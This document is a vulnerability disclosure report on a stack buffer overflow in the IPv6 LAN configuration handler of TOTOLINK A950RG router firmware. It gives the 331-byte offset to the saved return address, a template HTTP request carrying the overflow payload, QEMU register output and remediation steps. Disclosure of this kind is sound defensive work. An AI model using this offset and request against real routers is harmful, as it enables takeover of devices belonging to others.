# Report 03 — setIPv6LanCfg interfacenameds Stack-based Buffer Overflow (A950RG)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | A950RG |
| Firmware | V4.1.2cu.5268_B20221104 |
| SHA-256 | `fcf25f006f30575abb7356f0dd4325c4c952bd77f76b98166fbeb0de6c3d2c4f` |
| Binary | `/lib/cste_modules/ipv6.so` |
| Function | `ipv6.so:setIPv6LanCfg -> set_DhcpSParam` |
| CWE | CWE-121 |
| Auth required | Yes — valid web session |
| CVSS 3.1 | 7.2 — AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H (HIGH) |
| Firmware download | https://www.totolink.tw/support_view/A950RG |

## Summary

`ipv6.so:setIPv6LanCfg` calls `set_DhcpSParam` when `save` equals `Apply Changes` and `enable_dhcpv6s` is non-zero. The helper copies the request field `interfacenameds` into the caller's stack frame with an unbounded `strcpy`. 331 bytes of input reach the saved return address; with `331*A + BBBB` the exact vendor handler returned to `0x42424242` under QEMU, while `interfacenameds=br0` returned normally.

## Root Cause

### Vulnerability — unbounded `strcpy` of `interfacenameds`

```
POST /cgi-bin/cstecgi.cgi  {"topicurl":"setting/setIPv6LanCfg","save":"Apply Changes","enable_dhcpv6s":"1", ...}
  -> interfacenameds (attacker-controlled)
  -> ipv6.so:setIPv6LanCfg (Ghidra 0x14d90, frame 0x218, $ra at sp+0x214)
  -> set_DhcpSParam(&local @ sp+0x38)     (Ghidra 0x139ac)
  -> strcpy(param_4 + 0x91 = sp+0xc9, interfacenameds)
  -> saved $ra overwritten (offset 0x214 - 0xc9 = 331)
```

- The neighbouring fields `dnsaddr`, `addrPoolStart` and `addrPoolEnd` use the same unbounded copy pattern in this helper.
- No stack canary was observed; `ipv6.so` declares an executable stack (`GNU_STACK RWE`).
- `setting/setIPv6LanCfg` is not token-exempt, so a valid session is required.

## PoC

### Environment

- Vendor firmware rootfs executed under QEMU user-mode in a disposable, rootless sandbox.
- The vulnerable handler is invoked directly from the exact vendor module, with request and AP-MIB APIs backed by test fixtures.
- Loopback-only / private network namespace; no physical or internet-facing router was contacted.

### Step 1 — Benign control

```sh
python3 poc/repro_ipv6lan_overflow_qemu.py 0
```

`interfacenameds=br0`: the handler returns normally.

### Step 2 — Saved return address overwrite

```sh
python3 poc/repro_ipv6lan_overflow_qemu.py 1
```

`interfacenameds = 331*"A" + "BBBB"`. Captured QEMU registers:

```
r31 = 0x42424242
pc  = 0x42424242
```

### Request shape

The handler is reached through the authenticated management endpoint:

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json
Cookie: SESSION_ID=<valid-session>

{"topicurl":"setting/setIPv6LanCfg","token":"<valid-session>","save":"Apply Changes","enable_dhcpv6s":"1","interfacenameds":"<331 bytes> + <return address>"}
```

### Oracle scripts

| File | Purpose |
|---|---|
| `poc/repro_ipv6lan_overflow_qemu.py` | Exact-module harness: benign control (mode 0) and `$ra` overwrite (mode 1) |

## Impact

- Stack memory corruption in the management service, with control of the saved return address.
- Denial of service of the request handler.
- Because the stack is executable and no stack canary is present, arbitrary code execution in the context of the service is a plausible outcome.

**Preconditions:** valid web session; access to the management interface.

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode, isolated sandbox (exact vendor module) |
| Reproduction level | Handler-level (direct invocation of the vulnerable function) |
| Full HTTP path | Not demonstrated |
| Network isolation | Loopback-only / private namespace |
| Controls | `interfacenameds=br0` returns normally |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `poc/repro_ipv6lan_overflow_qemu.py` |

## Limitations

- Reproduced at handler level; an end-to-end request through lighttpd and the CGI dispatcher could not be completed in the emulator (the CGI process faulted under QEMU before dispatch).
- Code execution was not demonstrated for this handler.
- The privilege level of the service process on a physical device was not verified.

## Remediation

1. Replace `strcpy`/`strcat`/`sprintf` with bounded variants (`snprintf`, `strlcpy`) sized to the destination.
2. Reject inputs longer than the documented field length on the server side before copying.
3. Build with stack protector, non-executable stack and ASLR.
4. Restrict the management interface to trusted networks.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
